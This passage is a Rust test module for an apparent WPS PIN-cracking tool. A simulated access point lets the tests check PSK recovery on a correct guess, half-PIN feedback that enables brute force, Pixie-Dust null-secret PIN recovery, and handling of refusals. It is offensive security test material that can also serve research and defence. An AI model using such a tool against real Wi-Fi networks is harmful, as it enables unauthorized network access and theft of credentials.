    impl WpsTransport for QueueTransport<'_> {
        fn send_until_ack(&mut self, frame: &[u8], _max_retries: usize) -> io::Result<bool> {
            self.tx.lock().unwrap().push(frame.to_vec());
            if let Some(responder) = &mut self.responder {
                let replies = responder(frame);
                self.push_reply(replies);
            }
            Ok(true)
        }

        fn send_no_wait(&mut self, frame: &[u8]) -> io::Result<()> {
            self.tx.lock().unwrap().push(frame.to_vec());
            if let Some(responder) = &mut self.responder {
                let replies = responder(frame);
                self.push_reply(replies);
            }
            Ok(())
        }

        fn recv(&mut self, timeout: Duration) -> Option<Vec<u8>> {
            let deadline = Instant::now() + timeout;
            let mut rx = self.rx.lock().unwrap();
            loop {
                if let Some(frame) = rx.pop_front() {
                    return Some(frame);
                }
                let now = Instant::now();
                if now >= deadline {
                    return None;
                }
                rx = self.ready.wait_timeout(rx, deadline - now).unwrap().0;
            }
        }
    }

    /// The AP side of one WPS exchange. Knows the real PIN + PSK. Builds its
    /// own M1/M3/M5/M7 with hand-rolled TLVs (not the registrar's builders),
    /// so this isn't one code path graded against itself. The crypto
    /// primitives are anchored externally in the protocol/crypto tests; the
    /// on-air correctness against a real AP's independent stack is what
    /// wps_probe.py proves.
    struct FakeEnrollee {
        real_pin: String,
        psk: Vec<u8>,
        ssid: Vec<u8>,
        priv_key: Vec<u8>,
        pke: Vec<u8>,
        nonce_e: Vec<u8>,
        e_s1: Vec<u8>,
        e_s2: Vec<u8>,
        authkey: Option<Vec<u8>>,
        keywrapkey: Option<Vec<u8>>,
        psk1: Option<Vec<u8>>,
        psk2: Option<Vec<u8>>,
        pkr: Option<Vec<u8>>,
        r_hash2: Option<Vec<u8>>,
        last_recv: Vec<u8>,
        eap_id: u8,
        over: bool,
    }

    impl FakeEnrollee {
        fn new(real_pin: &str, psk: &str, ssid: &str) -> Self {
            let (priv_key, pke) = dh_generate_keypair().expect("dh keypair");
            Self {
                real_pin: real_pin.to_string(),
                psk: psk.as_bytes().to_vec(),
                ssid: ssid.as_bytes().to_vec(),
                priv_key,
                pke,
                nonce_e: os_random(16).expect("nonce"),
                e_s1: os_random(16).expect("nonce"),
                e_s2: os_random(16).expect("nonce"),
                authkey: None,
                keywrapkey: None,
                psk1: None,
                psk2: None,
                pkr: None,
                r_hash2: None,
                last_recv: Vec::new(),
                eap_id: 1,
                over: false,
            }
        }

        /// Dispatch one frame the registrar sent; return the frames to queue
        /// for the registrar (the baseline's concurrent `run()` task).
        fn respond(&mut self, frame: &[u8]) -> Vec<Vec<u8>> {
            if self.over {
                return Vec::new();
            }
            if is_eapol_start(frame) {
                return vec![self.req_identity(self.eap_id)];
            }
            let Some(parsed) = parse_rx_frame(frame) else {
                return Vec::new();
            };
            if parsed.eap_type == EAP_TYPE_IDENTITY && parsed.eap_code == EAP_RESPONSE {
                return vec![self.send_m1()];
            }
            match parsed.wsc_msg_type {
                WPS_M2 => vec![self.on_m2(&parsed)],
                WPS_M4 => match self.on_m4(&parsed) {
                    // Rejected: the NACK ends the exchange.
                    Some(nack) => vec![nack],
                    None => vec![self.m5_frame()],
                },
                WPS_M6 => vec![self.on_m6(&parsed)],
                WPS_WSC_NACK => {
                    self.over = true;
                    Vec::new()
                }
                _ => Vec::new(),
            }
        }

        fn next_id(&mut self) -> u8 {
            self.eap_id += 1;
            self.eap_id
        }

        fn send_m1(&mut self) -> Vec<u8> {
            let attrs = [
                tlv_u8(ATTR_VERSION, 0x10),
                tlv_u8(ATTR_MSG_TYPE, WPS_M1),
                tlv(ATTR_ENROLLEE_NONCE, &self.nonce_e),
                tlv(ATTR_PUBLIC_KEY, &self.pke),
                tlv(ATTR_MAC_ADDR, &MAC_E),
            ]
            .concat();
            self.last_recv = attrs.clone();
            let id = self.next_id();
            self.req_wsc(id, &attrs)
        }

        fn on_m2(&mut self, parsed: &ParsedEap) -> Vec<u8> {
            let pkr = parsed.attrs[&ATTR_PUBLIC_KEY].clone();
            let nonce_r = parsed.attrs[&ATTR_REGISTRAR_NONCE].clone();
            let shared = dh_shared_secret(&pkr, &self.priv_key);
            let (authkey, keywrapkey, _) = derive_keys(&shared, &self.nonce_e, &MAC_E, &nonce_r);
            let (psk1, psk2) = derive_psk(&authkey, &self.real_pin).expect("ascii pin");
            let e_hash1 = e_or_r_hash(&authkey, &self.e_s1, &psk1, &self.pke, &pkr);
            let e_hash2 = e_or_r_hash(&authkey, &self.e_s2, &psk2, &self.pke, &pkr);
            let mut body = [
                tlv_u8(ATTR_VERSION, 0x10),
                tlv_u8(ATTR_MSG_TYPE, WPS_M3),
                tlv(ATTR_REGISTRAR_NONCE, &nonce_r),
                tlv(ATTR_E_HASH1, &e_hash1),
                tlv(ATTR_E_HASH2, &e_hash2),
            ]
            .concat();
            let auth = authenticator(&authkey, &self.last_recv, &body);
            body.extend_from_slice(&tlv(ATTR_AUTHENTICATOR, &auth));
            self.authkey = Some(authkey.to_vec());
            self.keywrapkey = Some(keywrapkey.to_vec());
            self.psk1 = Some(psk1.to_vec());
            self.psk2 = Some(psk2.to_vec());
            self.pkr = Some(pkr);
            self.last_recv = parsed.raw_wsc_attrs.clone();
            let id = self.next_id();
            self.req_wsc(id, &body)
        }

        /// Verify the first half; `Some(nack)` rejects (exchange over), `None`
        /// lets the registrar continue with M5.
        fn on_m4(&mut self, parsed: &ParsedEap) -> Option<Vec<u8>> {
            self.r_hash2 = Some(parsed.attrs[&ATTR_R_HASH2].clone());
            let r_s1 = self.decrypt_settings(&parsed.attrs[&ATTR_ENCR_SETTINGS], ATTR_R_SNONCE1);
            let computed = e_or_r_hash(
                self.authkey.as_ref().unwrap(),
                &r_s1,
                self.psk1.as_ref().unwrap(),
                &self.pke,
                self.pkr.as_ref().unwrap(),
            );
            let ok = &computed[..] == parsed.attrs[&ATTR_R_HASH1].as_slice();
            self.last_recv = parsed.raw_wsc_attrs.clone();
            if ok {
                return None;
            }
            let nack = build_wsc_nack(&self.nonce_e, &[0u8; 16], 0);
            let id = self.next_id();
            self.over = true;
            Some(self.req_wsc(id, &nack))
        }

        fn m5_frame(&mut self) -> Vec<u8> {
            let inner = tlv(ATTR_E_SNONCE1, &self.e_s1);
            let body = [
                tlv_u8(ATTR_VERSION, 0x10),
                tlv_u8(ATTR_MSG_TYPE, WPS_M5),
                tlv(ATTR_ENCR_SETTINGS, &self.enc(&inner)),
            ]
            .concat();
            let id = self.next_id();
            self.req_wsc(id, &body)
        }

        /// Verify the second half; replies M7 (correct) or a NACK (wrong).
        /// Terminal either way, like the baseline's run loop.
        fn on_m6(&mut self, parsed: &ParsedEap) -> Vec<u8> {
            let r_s2 = self.decrypt_settings(&parsed.attrs[&ATTR_ENCR_SETTINGS], ATTR_R_SNONCE2);
            let computed = e_or_r_hash(
                self.authkey.as_ref().unwrap(),
                &r_s2,
                self.psk2.as_ref().unwrap(),
                &self.pke,
                self.pkr.as_ref().unwrap(),
            );
            let ok = &computed[..] == self.r_hash2.as_deref().unwrap_or(&[]);
            self.over = true;
            if ok {
                // Second half correct → disclose the AP's config (the prize).
                let inner = [
                    tlv(ATTR_E_SNONCE2, &self.e_s2),
                    tlv(ATTR_SSID, &self.ssid),
                    tlv(ATTR_NETWORK_KEY, &self.psk),
                ]
                .concat();
                let body = [
                    tlv_u8(ATTR_VERSION, 0x10),
                    tlv_u8(ATTR_MSG_TYPE, WPS_M7),
                    tlv(ATTR_ENCR_SETTINGS, &self.enc(&inner)),
                ]
                .concat();
                let id = self.next_id();
                return self.req_wsc(id, &body);
            }
            let nack = build_wsc_nack(&self.nonce_e, &[0u8; 16], 0);
            let id = self.next_id();
            self.req_wsc(id, &nack)
        }

        fn decrypt_settings(&self, enc: &[u8], attr: u16) -> Vec<u8> {
            let plain = pkcs5_unpad(
                &aes128_cbc_decrypt(self.keywrapkey.as_ref().unwrap(), &enc[..16], &enc[16..])
                    .expect("decrypt"),
            );
            parse_tlvs(&plain)[&attr].clone()
        }

        fn enc(&mut self, inner: &[u8]) -> Vec<u8> {
            let kwa = key_wrap_authenticator(self.authkey.as_ref().unwrap(), inner);
            let mut plain = inner.to_vec();
            plain.extend_from_slice(&tlv(ATTR_KEY_WRAP_AUTH, &kwa));
            let plain = pkcs5_pad(&plain, 16);
            let iv = os_random(16).expect("iv");
            let mut out = iv.clone();
            out.extend_from_slice(
                &aes128_cbc_encrypt(self.keywrapkey.as_ref().unwrap(), &iv, &plain)
                    .expect("encrypt"),
            );
            out
        }

        // ----- enrollee-side framing (EAP-Request, FromDS) ------------------

        fn req_wsc(&self, eap_id: u8, attrs: &[u8]) -> Vec<u8> {
            let mut exp = vec![EAP_TYPE_EXPANDED];
            exp.extend_from_slice(&WFA_VENDOR_ID);
            exp.extend_from_slice(&WFA_VENDOR_TYPE_SIMPLECONFIG);
            exp.extend_from_slice(&[WSC_MSG, 0x00]);
            exp.extend_from_slice(attrs);
            let mut eap = vec![EAP_REQUEST, eap_id];
            eap.extend_from_slice(&u16::try_from(4 + exp.len()).unwrap_or(u16::MAX).to_be_bytes());
            eap.extend_from_slice(&exp);
            self.wrap_eapol(&eap)
        }

        fn req_identity(&self, eap_id: u8) -> Vec<u8> {
            let mut eap = vec![EAP_REQUEST, eap_id];
            eap.extend_from_slice(&5u16.to_be_bytes());
            eap.push(EAP_TYPE_IDENTITY);
            self.wrap_eapol(&eap)
        }

        fn wrap_eapol(&self, eap: &[u8]) -> Vec<u8> {
            let mut x = vec![DOT1X_VERSION, DOT1X_TYPE_EAP_PACKET];
            x.extend_from_slice(&u16::try_from(eap.len()).unwrap_or(u16::MAX).to_be_bytes());
            x.extend_from_slice(eap);
            let mut frame = vec![0x08, 0x02, 0x00, 0x00];
            frame.extend_from_slice(&STA);
            frame.extend_from_slice(&BSSID);
            frame.extend_from_slice(&BSSID);
            frame.extend_from_slice(&[0x00, 0x00]);
            frame.extend_from_slice(&LLC_SNAP_EAPOL);
            frame.extend_from_slice(&x);
            frame
        }
    }

    fn is_eapol_start(frame: &[u8]) -> bool {
        let end = frame.len().min(40);
        (22..end).any(|index| {
            index + 8 <= end
                && frame[index..index + 8] == LLC_SNAP_EAPOL
                && frame.get(index + 9).copied() == Some(DOT1X_TYPE_EAPOL_START)
        })
    }

    fn run(real_pin: &str, guess: &str) -> AttemptOutcome {
        run_with(real_pin, guess, "supersecret123", "TestNet", None, None)
    }

    fn run_with(
        real_pin: &str,
        guess: &str,
        psk: &str,
        ssid: &str,
        e_s1: Option<Vec<u8>>,
        e_s2: Option<Vec<u8>>,
    ) -> AttemptOutcome {
        let mut enrollee = FakeEnrollee::new(real_pin, psk, ssid);
        if let Some(e_s1) = e_s1 {
            enrollee.e_s1 = e_s1;
        }
        if let Some(e_s2) = e_s2 {
            enrollee.e_s2 = e_s2;
        }
        let (_tx, _rx, transport) = QueueTransport::with_responder(|frame| enrollee.respond(frame));
        let mut reg = WpsRegistrar::new(transport, &BSSID, &STA, CHANNEL, WSC_2_0)
            .with_msg_timeout(Duration::from_secs_f64(1.0))
            .with_eapol_start_timeout(Duration::from_secs_f64(1.0))
            .with_eapol_open_wait(Duration::ZERO);
        reg.try_pin(guess)
    }

    #[test]
    fn correct_pin_recovers_psk() {
        let out = run("12345670", "12345670");
        assert_eq!(out.result, PinResult::Success);
        assert_eq!(out.psk.as_deref(), Some("supersecret123"));
        assert_eq!(out.ssid.as_deref(), Some("TestNet"));
        // The campaign's headline log line:
        let line =
            format!("WPS PIN {} CORRECT, PASSWORD: {}", out.pin, out.psk.as_deref().unwrap_or(""));
        assert_eq!(line, "WPS PIN 12345670 CORRECT, PASSWORD: supersecret123");
    }

    #[test]
    fn wrong_first_half() {
        let out = run("12345670", "99995670");
        assert_eq!(out.result, PinResult::FirstHalfWrong);
        assert!(!out.first_half_ok());
        assert_eq!(format!("WPS PIN {} incorrect", out.pin), "WPS PIN 99995670 incorrect");
    }

    #[test]
    fn correct_first_half_wrong_second() {
        let out = run("12345670", "12349999");
        assert_eq!(out.result, PinResult::SecondHalfWrong);
        // The M5 reply says 1234 is right.
        assert!(out.first_half_ok());
    }

    #[test]
    fn m3_outcome_carries_pixie_bundle() {
        let zero = vec![0u8; SECRET_NONCE_LEN];
        let out = run_with(
            "12345670",
            "99995670",
            "supersecret123",
            "TestNet",
            Some(zero.clone()),
            Some(zero),
        );

        assert_eq!(out.result, PinResult::FirstHalfWrong);
        let pixie = out.pixie.expect("pixie bundle");
        assert!(!pixie.pke.is_empty());
        assert!(!pixie.pkr.is_empty());
        assert!(!pixie.e_nonce.is_empty());
        assert!(!pixie.authkey.is_empty());
        let config = PixieConfig { modes: vec![PixieMode::NullSecret], ..PixieConfig::default() };
        assert_eq!(recover_pin_with(&pixie, &config).pin.as_deref(), Some("12345670"));
    }

    #[test]
    fn psk_only_revealed_on_full_match() {
        let out = run("12345670", "12340000");
        assert_eq!(out.psk, None);
    }

    #[test]
    fn nack_carries_config_error_and_reached_m1() {
        // A NACK is the AP *answering*: reached_m1 is set once the exchange
        // started, and the config-error stamped into the NACK is de-swallowed
        // onto the outcome (FakeEnrollee's build_wsc_nack uses code 0 = "No Error").
        let out = run("12345670", "99995670");
        assert_eq!(out.result, PinResult::FirstHalfWrong);
        assert!(out.reached_m1);
        assert_eq!(out.config_error, Some(0));
    }

    #[test]
    fn describe_frame_names_mgmt_and_data() {
        // The WPS trace must name non-WSC frames so a disassoc/deauth (AP
        // kicking us) is legible.
        assert_eq!(describe_frame(&[0xa0]), "mgmt/DISASSOC");
        assert_eq!(describe_frame(&[0xc0]), "mgmt/DEAUTH");
        assert_eq!(describe_frame(&[0xb0]), "mgmt/auth");
        assert_eq!(describe_frame(&[0x08]), "data");
        assert_eq!(describe_frame(&[0x88]), "qos-data");
    }

    #[test]
    fn should_stop_aborts_promptly() {
        // A user Stop mid-exchange must abort within one recv window
        // (ABORTED), not block up to overall_timeout, else the interrupted
        // attempt logs long after Stop was clicked.
        let (_tx, _rx, transport) = QueueTransport::new();
        let mut reg = WpsRegistrar::new(transport, &BSSID, &STA, CHANNEL, WSC_2_0)
            .with_eapol_start_timeout(Duration::from_millis(20))
            .with_msg_timeout(Duration::from_millis(20))
            .with_overall_timeout(Duration::from_secs(30))
            .with_eapol_open_wait(Duration::ZERO)
            .with_should_stop(|| true);
        let out = reg.try_pin("12345670"); // << 30s overall
        assert_eq!(out.result, PinResult::Aborted);
    }

    fn deauth_frame(reason: u16) -> Vec<u8> {
        // A mgmt deauth (0xC0) from the AP; reason code at [24:26].
        let mut frame = vec![0xc0, 0x00];
        frame.extend_from_slice(&[0x00; 22]);
        frame.extend_from_slice(&reason.to_le_bytes());
        frame
    }

    fn eap_failure_frame(eap_id: u8) -> Vec<u8> {
        let mut payload = vec![DOT1X_VERSION, DOT1X_TYPE_EAP_PACKET, 0x00, 0x04];
        payload.extend_from_slice(&[EAP_FAILURE, eap_id, 0x00, 0x04]);
        build_data_frame(&BSSID, &BSSID, &STA, &payload)
    }

    #[test]
    fn deauth_before_m1_is_an_active_refusal() {
        // The AP kicking us off ends the attempt at once: resending into a dead
        // association only earns more class-3 kicks, and the campaign must hear
        // "refused", not "locked".
        let (_tx, _rx, transport) = QueueTransport::new();
        transport.prequeue(vec![deauth_frame(23)]);
        let mut reg = WpsRegistrar::new(transport, &BSSID, &STA, CHANNEL, WSC_2_0)
            .with_overall_timeout(Duration::from_secs(30))
            .with_max_resends(2)
            .with_eapol_open_wait(Duration::ZERO);
        let out = reg.try_pin("12345670"); // << 30s overall
        assert_eq!(out.result, PinResult::Timeout);
        assert!(out.refused);
        assert!(!out.reached_m1);
        assert_eq!(out.detail, "deauth (802.1X-auth-failed)");
    }

    #[test]
    fn eap_failure_before_m1_is_an_active_refusal() {
        // An EAP-Failure answering our Identity is the AP's authenticator
        // refusing an external registrar (locked / no AP PIN), not a wrong PIN
        // and not a silent lock strike.
        let (_tx, _rx, transport) = QueueTransport::new();
        transport.prequeue(vec![eap_failure_frame(1)]);
        let mut reg = WpsRegistrar::new(transport, &BSSID, &STA, CHANNEL, WSC_2_0)
            .with_overall_timeout(Duration::from_secs(30))
            .with_eapol_open_wait(Duration::ZERO);
        let out = reg.try_pin("12345670");
        assert_eq!(out.result, PinResult::ProtoError);
        assert!(out.refused);
        assert_eq!(out.detail, "EAP-FAIL before PIN answer");
    }

    #[test]
    fn an_m5_or_m7_before_m1_is_a_protocol_error() {
        for msg_type in [WPS_M5, WPS_M7] {
            let (_tx, _rx, transport) = QueueTransport::new();
            let enrollee = FakeEnrollee::new("12345670", "x", "y");
            let frame = enrollee.req_wsc(
                1,
                &[tlv_u8(ATTR_VERSION, 0x10), tlv_u8(ATTR_MSG_TYPE, msg_type)].concat(),
            );
            transport.prequeue(vec![frame]);
            let mut reg = WpsRegistrar::new(transport, &BSSID, &STA, CHANNEL, WSC_2_0)
                .with_msg_timeout(Duration::from_millis(200))
                .with_eapol_start_timeout(Duration::from_millis(200))
                .with_overall_timeout(Duration::from_secs(1))
                .with_eapol_open_wait(Duration::ZERO);
            let out = reg.try_pin("12345670");
            assert_eq!(out.result, PinResult::ProtoError, "msg_type {msg_type:#04x}");
        }
    }
}
